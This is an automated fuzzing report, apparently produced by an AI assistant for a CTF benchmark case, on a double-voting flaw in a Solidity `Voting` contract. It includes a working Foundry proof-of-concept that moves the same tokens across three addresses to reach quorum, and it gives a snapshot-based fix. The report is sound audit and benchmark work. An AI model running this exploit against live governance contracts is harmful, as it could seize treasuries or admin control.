# Ultrafuzz report

| Issue id | Title |
| --- | --- |
| H-01 | [[H-01] - Voting power is read live at vote time, so the same tokens can vote again from each new address](#h-01---voting-power-is-read-live-at-vote-time-so-the-same-tokens-can-vote-again-from-each-new-address) |

The report contains 1 issues, with severity distribution 1 high, 0 medium, and 0 low.

Ultrafuzz is an automated smart-contract fuzzing campaign assistant. Issues below are machine-generated findings that must be manually validated. This report is not a security review and does not guarantee the protocol is secure.

## Run summary

- Run ID: `ctfbench-case-06-ultrafuzz`
- Repository: `unavailable`
- Commit: `unavailable`
- Elapsed time: `~0m 41s (share of a 7m 38s single-session run over 11 cases)`
- Models used: `Claude (Kiro workflow default model; the exact model version string is not exposed inside the session)`
- Tokens used: `unavailable`
- Estimated spend: `unavailable`
- Audit profile: `default (reduced, manually executed; see run.md)`

Target: `src/Contract.sol`, `Voting`, a single-proposal quorum vote that executes an arbitrary call.

## [H-01] - Voting power is read live at vote time, so the same tokens can vote again from each new address

Attacker can vote, transfer the underlying voting power to a fresh address, and vote again, which leads to `totalVotes` counting the same power many times until `quorumVotes` is reached and anyone can run `executeProposal`. `vote` reads `votingPowerContract.votingPower(msg.sender)` at the current block and only blocks repeat votes per address; there is no snapshot block or lock of the counted power.

### Severity

- **Impact**: High: The proposal call to `proposalTarget` executes without real quorum; with a treasury or admin target this moves assets.
- **Likelihood**: Medium: Requires a transferable power source such as a token balance, which is the usual implementation of `votingPower`.
- **Source nodes**: `dynamic:threat:governance:double-vote`, `goal-roaming`, `time-warp-sequences`

### Proof of Concept

1. Quorum is 1000; Attacker holds 400 power.
2. Attacker votes, transfers 400 to address B, B votes, transfers to C, C votes.
3. `totalVotes` is 1200 and `executeProposal` succeeds.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "target/Contract.sol";

contract BalancePower is IVotingPower {
    mapping(address => uint256) public balanceOf;
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function transfer(address to, uint256 a) external { balanceOf[msg.sender] -= a; balanceOf[to] += a; }
    function votingPower(address account) external view returns (uint256) { return balanceOf[account]; }
}

contract Target {
    bool public hit;
    function act() external { hit = true; }
}

contract DoubleVoteTest is Test {
    BalancePower power;
    Voting voting;
    Target target;

    function setUp() public {
        power = new BalancePower();
        target = new Target();
        voting = new Voting(address(power), 1000, address(target), abi.encodeCall(Target.act, ()));
        power.mint(address(0xA), 400); // attacker owns 40% of quorum
    }

    function test_sameTokensVoteManyTimes() public {
        address[3] memory s = [address(0xA), address(0xB), address(0xC)];
        for (uint256 i = 0; i < 3; i++) {
            vm.prank(s[i]);
            voting.vote();
            if (i < 2) {
                vm.prank(s[i]);
                power.transfer(s[i + 1], 400);
            }
        }
        assertEq(voting.totalVotes(), 1200);
        voting.executeProposal();
        assertTrue(target.hit(), "proposal executed with 400 real power vs 1000 quorum");
    }
}
```

### Remediation

Read voting power at a fixed snapshot, for example `getPastVotes(msg.sender, snapshotBlock)` from an `ERC20Votes` source, and fix `snapshotBlock` at proposal creation.

## Property implementation coverage

`unavailable` (stateful invariant pipeline not run in this reduced mode).

## Goal search coverage

Threat goals and class goals were derived per case from the threat model; see the source nodes on each issue.

## Non-production outcomes

| Outcome | Classification | Reason |
| --- | --- | --- |
| No voting period, no against votes and immediate execution once quorum is reached | `spec-gated` | The contract has no deadline or opposition mechanism; whether this is acceptable is a product decision. |
| `quorumVotes` can be set to zero | `defensive-hardening` | With zero quorum `executeProposal` works without any vote; a deployment-parameter mistake. |
